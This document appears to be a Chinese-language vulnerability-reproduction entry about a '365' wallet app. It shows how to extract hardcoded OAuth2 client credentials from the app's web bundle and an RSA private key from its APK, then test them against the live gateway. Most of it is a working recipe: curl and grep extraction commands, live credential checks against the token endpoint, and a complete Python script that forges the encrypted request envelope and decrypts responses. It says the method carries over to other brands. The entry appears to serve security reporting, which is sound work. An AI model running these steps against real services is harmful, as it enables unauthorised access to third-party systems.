# 365 品牌钱包：H5 bundle 硬编码 OAuth2 client 凭据 + APK RSA-1024 私钥解密 App 网关响应信封

> 通用化：`<H5HOST>` = 品牌 H5 静态站，`<GW>` = App 网关（本例 aaa.cichhhtx.cc），`<DIST>` = APK 分发域。
> 凭据与密钥**一律从本次取到的制品现取**，本文所有真实值已脱敏。密钥随构建轮换，跨版本/跨品牌套用必然失败。

## 1. 结论（写报告时照这个边界）

1. H5 SPA 的 `/static/js/index-<hash>.js` 运行时配置里**明文**写着 OAuth2 client 的 Basic 凭据（`BASIC_TOKEN="<base64(client:secret)>"`），另含响应密钥配置 `API_PRIVATE_KEY` / `API_PUBLIC_KEY`。
2. 该 client 凭据在**活的品牌网关** `<GW>` 上被服务端接受：带 `Authorization: Basic` 调 `/auth/oauth/token` 会进入业务层（返回应用层「用户名或密码错误」500），**不带则被 Spring Security 直接 401**。这是「凭据泄露 + 已验活」，不是纸面泄露。
3. 官方 APK 的 `assets/api_private.pem`（裸 base64 PKCS#8，1024-bit RSA）**就是网关响应解密密钥**：用它解密 `POST /<32位大写hex>` 返回的 base64 密文，可得结构化明文 JSON（已解出 `com.tsfjlink.app` 版本配置、`{"status":401,...}` 等）。
4. 因此「App 层 RSA 响应加密」对任何下载过公开 H5/APK 的人**不构成机密性控制**；但业务接口仍要 token（401），**未**取得后台/数据库/用户数据权限。不要把它写成认证绕过或数据泄露。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | H5 站、分发域、网关均公网可达；执行机有代理/TUN 时**必须** `--noproxy '*'`（requests `trust_env=False`） |
| 凭据 | 零账号、零 Cookie、零 token |
| 工具 | curl、grep、unzip/python3 zipfile、base64、openssl、python3 + pycryptodome |
| 边界 | 只用不存在/自控手机号做凭据验活；只读 GET 业务；不安装运行 APK；不写业务数据 |

## 3. 取制品

### 3.1 H5 bundle（拿 client 凭据）

```bash
curl -s --noproxy '*' https://<H5HOST>/pc.html            # 通常只是一个 iframe → /index.html
curl -s --noproxy '*' https://<H5HOST>/index.html | grep -oE '/static/js/[^"]+\.js' | head
curl -s --noproxy '*' https://<H5HOST>/static/js/index-<hash>.js -o bundle.js
grep -oE 'BASIC_TOKEN[^,;]{0,80}|API_PRIVATE_KEY[^,;]{0,80}|API_PUBLIC_KEY[^,;]{0,80}' bundle.js
```

命中形态：
```
BASIC_TOKEN="<REDACTED: base64(client:secret)>=="
API_PRIVATE_KEY="<REDACTED: 裸 base64 PKCS#8 私钥>"
```
`BASIC_TOKEN` 的 base64 解码即 `client:secret`，可直接塞进 `Authorization: Basic`。

### 3.2 APK（拿响应解密私钥）

```bash
curl -sk --noproxy '*' -o app.apk 'https://<DIST>/<APKNAME>.apk?token=anything'
unzip -l app.apk | grep -iE 'assets/.*\.pem'
python3 -c "import zipfile;open('api_private.pem','wb').write(zipfile.ZipFile('app.apk').read('assets/api_private.pem'))"
python3 -c "import zipfile;open('api_public.pem','wb').write(zipfile.ZipFile('app.apk').read('assets/api_public.pem'))"
```

### 3.3 私钥验真（关键判据，别省）

```bash
tr -d '\r\n' < api_private.pem | base64 -d > priv.der
openssl pkey -inform DER -in priv.der -noout -text
```
必须看到 `Private-Key: (1024 bit)` 且 `privateExponent/prime1/prime2/exponent1/exponent2/coefficient` 齐全。只有 modulus+publicExponent = 拿到公钥，结论不成立。

## 4. client 凭据验活（带阴性对照）

| # | 请求 | 期望 | 含义 |
|---|---|---|---|
| A | `POST /auth/policy/getVersion`（明文，无信封） | 200 `{"code":200,"data":{"package":...}}` | 确认该网关是同一品牌活 API，`/auth/*` 免信封可达 |
| B | `POST /auth/oauth/token` + `Authorization: Basic <凭据>`，体 `grant_type=password&username=<不存在号码>&password=<任意>&scope=all` | 500 `{"code":500,"message":"用户名或密码错误"}` | **client 认证通过，进入业务层** |
| C | 同 B 但**去掉** `Authorization` 头 | 401，空响应体 | **阴性对照**：证明 B 的 500 不是无差别报错 |

```bash
# B
curl -s --noproxy '*' -i -X POST 'https://<GW>/auth/oauth/token' \
  -H 'Authorization: Basic <BASE64_CLIENT>' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'User-Agent: Mozilla/5.0 ...' \
  --data 'grant_type=password&username=13800000000&password=<REDACTED>&scope=all'
# C：去掉 -H 'Authorization: ...' 重发
```
判据：B=500 应用层报错 **且** C=401，两者不同 ⇒ 凭据有效。B、C 都是 401 ⇒ 凭据已失效/轮换，本条不成立。

## 5. 复刻信封并解密网关响应

请求形态：
```
POST /<32位大写HEX GUID> HTTP/1.1
Host: <GW>
encrypt_router: auth
encrypt_version: 1.0
Content-Type: text/plain

base64( 多段 RSA/ECB/PKCS1Padding(api_public.pem, URLEncode(JSON)) 拼接 )
```
明文 JSON 结构：
```json
{"method":"GET","path":"/auth/policy/getVersion","data":null,
 "contentType":"application/json","params":null,
 "timestamp":<毫秒>,"token":"","uid":"<uuid>","platform":"android"}
```
加密：1024-bit 密钥 PKCS1 v1.5 每块明文 ≤117B，逐块加密得 128B 密文，拼接后整体 base64。
解密：响应 base64 → 128B 分块 PKCS1_v1_5 解密 → 拼接 → URLDecode。

```python
import base64, json, time, uuid, urllib.parse, urllib.request
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5

priv = RSA.import_key(open('priv.der','rb').read())
pub  = RSA.import_key(open('api_public.pem','rb').read())   # 可能需按裸 base64 处理后 import

def enc(js):
    raw = urllib.parse.quote(json.dumps(js, separators=(',',':')), safe='').encode()
    c, out = PKCS1_v1_5.new(pub), b''
    for i in range(0, len(raw), 117):
        out += c.encrypt(raw[i:i+117])
    return base64.b64encode(out).decode()

def dec(b64):
    ct, d, out = base64.b64decode(b64), PKCS1_v1_5.new(priv), b''
    for i in range(0, len(ct), 128):
        out += d.decrypt(ct[i:i+128], b'__FAIL__')
    return urllib.parse.unquote(out.decode(errors='replace'))

js = {"method":"GET","path":"/auth/policy/getVersion","data":None,
      "contentType":"application/json","params":None,
      "timestamp":int(time.time()*1000),"token":"",
      "uid":str(uuid.uuid4()),"platform":"android"}
req = urllib.request.Request(
    'https://<GW>/%032X' % uuid.uuid4().int,
    data=enc(js).encode(),
    headers={'encrypt_router':'auth','encrypt_version':'1.0',
             'User-Agent':'Mozilla/5.0','Content-Type':'text/plain'})
op = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # 强制直连
print(dec(op.open(req, timeout=30).read().decode()))
```

期望回显（本次实测）：
```json
{"code":200,"data":{"officialWebsite":"www.365.app","package":"com.tsfjlink.app",
 "versionNumber":"1.0.18","buildNumber":"56", ...},"message":"获取成功"}
```
同法解 `/wallet/list` → `{"status":401,"error":"Unauthorized","path":"/list"}`（业务需 token，印证不越权）。

### 钥匙归属对照（排除「随便一把能解」）
- 同一段密文换用 H5 通道私钥 / 同族其它品牌私钥解密 ⇒ **padding error**（填充失败），说明每个品牌/通道各有独立密钥对。
- 用 App 公钥去打 H5 的 AES 信封 ⇒ 明文 500「网关转发异常」或 403，且只能被 H5 自身私钥解出。

## 6. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| B 与 C 都 401 | client 凭据已轮换或网关换栈；重新从本次 bundle 取，别用旧值 |
| 加密后返回 500 明文「网关转发异常」 | 用错通道的公钥（H5 与 App 两套 key） |
| 一律 401 | 缺 `encrypt_router` 头，或 GUID 不是 32 位大写 hex |
| 解密 padding error | 私钥与本包/本网关不匹配（跨品牌/跨构建），或密文未按 128B 对齐 |
| 200 但 body 为 HTML 挑战页 | 走了系统代理，`--noproxy '*'` / `trust_env=False` |
| `grep 'BEGIN PRIVATE'` 无命中 | 本站私钥是裸 base64（无 PEM 头），用 `unzip -l` 找文件而不是 grep 头 |
| base64 -d 报错 | 先 `tr -d '\r\n'`；若含 `_-` 再 `tr '_-' '/+'` |

## 7. 与同类条目的关系

- 同 APK 的**仅泄露**视角见 `365wallet-android-apk-assets-apiprivatepem-rsa1024-barebase6`（kb 39721）：那条明确未验证线上可用性、只按凭据泄露定性；**本条是其升级**——同一把私钥已实测解密网关真实响应，并新增了 H5 侧 OAuth client 凭据的活体验活与 401 阴性对照。
- 同栈认证网关的其它面见 `authgw-plaintext-captcha2base64-...`（kb 39723，同一 aaa 网关的图形码/SMS 枚举）。
- 另一品牌（HDPay）的同类配方见 kb 39485 / 39490：方法可迁移，密钥与凭据**不可**迁移。